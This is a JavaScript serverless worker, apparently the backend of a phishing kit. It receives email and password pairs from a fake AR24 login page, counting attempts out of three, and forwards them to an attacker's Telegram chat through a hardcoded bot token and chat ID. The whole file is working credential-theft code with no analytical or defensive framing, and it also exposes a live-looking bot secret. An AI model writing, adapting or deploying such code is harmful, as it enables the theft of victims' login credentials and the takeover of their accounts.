const BOT_TOKEN = "8848822472:AAF4sOg6fOgjWaNHIpLBBdTuJM9wx0kBV30";

const CHAT_ID = 7949812468;

// Fonction pour échapper les caractères HTML
function escapeHtml(text) {
  const map = {
    "&": "&amp;",
    "<": "&lt;",
    ">": "&gt;",
    '"': "&quot;",
    "'": "&#039;",
  };
  return text.replace(/[&<>"']/g, (m) => map[m]);
}

export default {
  async fetch(request) {
    // Gérer CORS
    const origin = request.headers.get("Origin");
    const corsHeaders = {
      "Access-Control-Allow-Origin": origin || "*",
      "Access-Control-Allow-Methods": "POST, OPTIONS",
      "Access-Control-Allow-Headers": "Content-Type",
    };

    // Répondre aux requêtes OPTIONS EN PREMIER
    if (request.method === "OPTIONS") {
      return new Response(null, {
        status: 204,
        headers: corsHeaders,
      });
    }

    // Autoriser les requêtes POST uniquement
    if (request.method !== "POST") {
      return new Response("Method not allowed", { status: 405 });
    }

    try {
      // Récupérer et parser le JSON
      const data = await request.json();
      const { email, password, tentative } = data;

      // Valider les données
      if (!email || !password) {
        return new Response(
          JSON.stringify({ error: "Email et password requis" }),
          { status: 400, headers: { "Content-Type": "application/json", ...corsHeaders } }
        );
      }

      // Construire le message Telegram
      const timestamp = new Date().toLocaleString("fr-FR");
      const message = `🔐 <b>Tentative de connexion AR24</b>\n\n📧 <b>Email:</b> <code>${escapeHtml(email)}</code>\n🔑 <b>Mot de passe:</b> <code>${escapeHtml(password)}</code>\n📊 <b>Tentative:</b> ${tentative}/3\n⏰ <b>Heure:</b> ${timestamp}`;

      // Envoyer vers Telegram
      const telegramUrl = `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`;
      const telegramResponse = await fetch(telegramUrl, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          chat_id: CHAT_ID,
          text: message,
          parse_mode: "HTML",
        }),
      });

      if (!telegramResponse.ok) {
        const errorData = await telegramResponse.json();
        console.error(`Telegram error: ${JSON.stringify(errorData)}`);
        return new Response(
          JSON.stringify({
            status: "error",
            message: "Erreur lors de l'envoi vers Telegram",
            details: errorData,
          }),
          {
            status: 500,
            headers: { "Content-Type": "application/json", ...corsHeaders },
          }
        );
      }

      const telegramData = await telegramResponse.json();

      // Répondre au client
      return new Response(
        JSON.stringify({
          status: "success",
          message: "Données reçues et envoyées vers Telegram",
          messageId: telegramData.result?.message_id,
        }),
        {
          status: 200,
          headers: { "Content-Type": "application/json", ...corsHeaders },
        }
      );
    } catch (error) {
      console.error("Worker error:", error);
      return new Response(
        JSON.stringify({
          status: "error",
          message: error.message,
        }),
        {
          status: 500,
          headers: { "Content-Type": "application/json", ...corsHeaders },
        }
      );
    }
  },
};
